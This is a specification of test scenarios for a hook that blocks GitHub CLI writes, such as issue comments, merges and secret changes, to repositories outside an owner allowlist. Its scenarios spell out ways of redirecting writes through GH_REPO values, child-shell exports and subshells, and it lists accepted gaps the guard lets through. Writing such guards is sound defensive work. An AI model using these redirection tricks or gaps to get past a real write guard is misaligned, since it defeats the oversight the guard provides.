- **WHEN** the command is `GH_REPO="$R" gh issue comment 1 --body hi`, in a checkout of `evil/up`
- **THEN** the hook exits 2 on the checkout, and the same command allows in a checkout of `cameronsjo/tool`

#### Scenario: Command that never reads GH_REPO from an unowned checkout
- **WHEN** the command is `GH_REPO=cameronsjo/tool gh repo edit --description d`, in a checkout of `evil/up`
- **THEN** the hook exits 2, because `gh repo edit` writes to the checkout's repository

### Requirement: The hook process's GH_REPO is the command shell's
For rule 3, `guard-gh-write` SHALL assume, as an accepted assumption, that the `GH_REPO` in the hook process's environment is the one the command's shell hands gh, though a shell profile or session environment file could export a different one.

#### Scenario: Hook process value under rule 3
- **WHEN** the hook process has `GH_REPO=cameronsjo/tool` and the command is `gh pr merge 5 --squash`, in a checkout of `evil/up`
- **THEN** the hook allows on that value, without reading any profile or session environment file

### Requirement: Writes past their repository keep the checkout
`guard-gh-write` MUST NOT let a `GH_REPO` replace the checkout on `gh secret` or `gh variable` `set` or `delete` with `--org` (`-o`), or on `gh issue transfer`, whose real target (the org, the destination repo) it does not read.

#### Scenario: Org secret under an owned GH_REPO
- **WHEN** the command is `GH_REPO=cameronsjo/tool gh secret set TOKEN --org evil --body x`, `GH_REPO=cameronsjo/tool gh secret delete TOKEN --org evil` or `GH_REPO=cameronsjo/tool gh issue transfer 1 evil/up`, in a checkout of `evil/up`
- **THEN** the hook exits 2 on the checkout

### Requirement: A GH_REPO-filled placeholder is judged on the host gh sends it to
When `guard-gh-write` fills a `gh api` `repos/{owner}/…` placeholder from `GH_REPO`, it SHALL judge the filled repository on the endpoint URL's host, else the command's (`--hostname`, else `GH_HOST`, else the default host), and MUST NOT use a host the value names, with or without an exact shape: gh 2.104.0's `fillPlaceholders` (`pkg/cmd/api/api.go`) takes only `RepoOwner()` and `RepoName()`.

#### Scenario: Host-qualified GH_REPO with a relative placeholder endpoint
- **WHEN** `CADENCE_ALLOWED_OWNERS=github.com/cameronsjo`, `CADENCE_EXTRA_HOSTS=ghe.work.com`, and the command is `GH_REPO=ghe.work.com/cameronsjo/tool gh api -X POST repos/{owner}/{repo}/issues -f title=x`, in a checkout of `cameronsjo/tool` or `evil/up`
- **THEN** the hook allows, because gh writes to `cameronsjo/tool` on github.com; before this rule the value's own host was judged and the write blocked

#### Scenario: Placeholder sent to another host
- **WHEN** the same allowlists hold and the command is `GH_REPO=cameronsjo/tool gh api -X POST https://ghe.work.com/api/v3/repos/{owner}/{repo}/issues -f title=x`, or `GH_REPO=github.com/cameronsjo/tool gh api --hostname ghe.work.com -X POST repos/{owner}/{repo}/issues -f title=x`
- **THEN** the hook exits 2, because gh writes to `cameronsjo/tool` on `ghe.work.com`, which the allowlist does not cover

### Requirement: Run, cache, revert and unarchive writes
`guard-gh-write` SHALL treat `gh run delete`, `cancel` and `rerun`, `gh cache delete` and `gh pr revert` as writes, judged on the same targets as every other `-R` write. It SHALL treat `gh repo unarchive` as a write, judged on its argument, a URL included, or on the checkout when it has none. A bare name, which gh takes as a repo of the logged-in user, and an argument it cannot read MUST be allowed. With `--help` or `-h`, none of these six is a write.

#### Scenario: Run, cache and revert writes on an unowned repo
- **WHEN** the command is `gh run delete 1`, `gh run cancel 1`, `gh run rerun 1`, `gh cache delete --all` or `gh pr revert 1`, with `-R evil/x`
- **THEN** the hook exits 2 naming `evil/x`, and the fix names the allowed owner with `<repo>`, never the target's own name

#### Scenario: The same writes on an owned repo
- **WHEN** one of those commands has `-R cameronsjo/tool`, a no-value flag (`--force`, `--failed`) or an attached value (`-j7`) before it included, in a checkout of `evil/up`, or runs with no `-R` in a checkout of `cameronsjo/tool`
- **THEN** the hook allows

#### Scenario: Unarchive on an unowned repo
- **WHEN** the command is `gh repo unarchive evil/x --yes`
- **THEN** the hook exits 2, and the fix is `gh repo unarchive cameronsjo/<repo>`, because the verb has no `-R` flag

#### Scenario: Unarchive of an owned URL or a bare name
- **WHEN** the command is `gh repo unarchive https://github.com/cameronsjo/x --yes` or `gh repo unarchive x --yes`, in a checkout of `evil/up`
- **THEN** the hook allows

### Requirement: gh writes left out of the write set
`guard-gh-write` MUST allow, as an accepted gap, the gh writes outside its write set, whatever their target: `gh repo sync`, `gh pr update-branch`, `gh issue pin`, `unpin` and `develop`, and `gh discussion create`, `edit` and `comment`.

#### Scenario: Issue pin on an unowned repo
- **WHEN** the command is `gh issue pin 1 -R evil/x`
- **THEN** the hook allows

### Requirement: gh write in a subshell
`guard-gh-write` and `inject-gh-write-context` SHALL read a `gh` write directly after a subshell's opening parenthesis, `(gh …)`, as they read it after a blank, also behind `do`, `then`, `else`, `elif`, `while`, `until`, `if`, `!`, `time` or `{`, and SHALL NOT read the closing parenthesis as part of its last word.

#### Scenario: Unowned write glued to the paren
- **WHEN** the command is `(gh issue create -R evil/x --title t)`
- **THEN** `guard-gh-write` exits 2 naming `evil/x`

#### Scenario: Owned write glued to the paren
- **WHEN** the command is `(gh pr merge 5 -R cameronsjo/x)`, with or without a redirect such as `2>&1` after it, and only the repository `cameronsjo/x` is allowed
- **THEN** `guard-gh-write` allows

### Requirement: GH_REPO exported inside a child shell
`guard-gh-write` SHALL apply a literal `export GH_REPO=` in the script of a shell wrapper (`bash -c '…'`, `sh -c '…'`) to the later `gh` writes in that same script, beside the checkout. It MUST NOT apply it to a command after the wrapper. When the whole command is one single-quoted `bash -c` or `sh -c` script that is the export followed only by plain `gh` commands, the checkout SHALL NOT be judged, as when that script is typed.

#### Scenario: Export and write in one child shell
- **WHEN** the command is `bash -c 'export GH_REPO=evil/x; gh issue comment 1 --body hi'`, in a checkout of `cameronsjo/tool`
- **THEN** the hook exits 2 naming `evil/x`

#### Scenario: Owned export over an unowned checkout
- **WHEN** the command is `bash -c 'export GH_REPO=cameronsjo/x; gh pr merge 5'`, in a checkout whose `github` or `origin` remote is `evil/x`
- **THEN** the hook allows

#### Scenario: Export in a subshell
- **WHEN** the command is `(export GH_REPO=evil/x; gh pr merge 5)`, in a checkout of `cameronsjo/tool`
- **THEN** the hook allows, an accepted gap: an `export` in a parenthesized group is not read

### Requirement: Remote named github
In a checkout with no `upstream` remote, `guard-gh-write` SHALL judge an untargeted write on a remote named `github` as well as on `origin`, because gh ranks its remotes `upstream`, `github`, `origin`. The write MUST be owned on both, and a block SHALL name each remote. When git config has a `remote.<name>.gh-resolved` value (`gh repo set-default`) and `github`'s is not `base`, the `github` remote SHALL NOT be judged.

#### Scenario: Unowned github remote beside an owned origin
- **WHEN** the command is `gh issue create --title t`, in a checkout whose `origin` is `cameronsjo/x` and whose `github` remote is `evil/x`
- **THEN** the hook exits 2 naming both remotes and offering `-R cameronsjo/x` for `origin`

#### Scenario: Default repository set to origin
- **WHEN** the same command runs after `gh repo set-default` picked `origin`
- **THEN** the hook allows
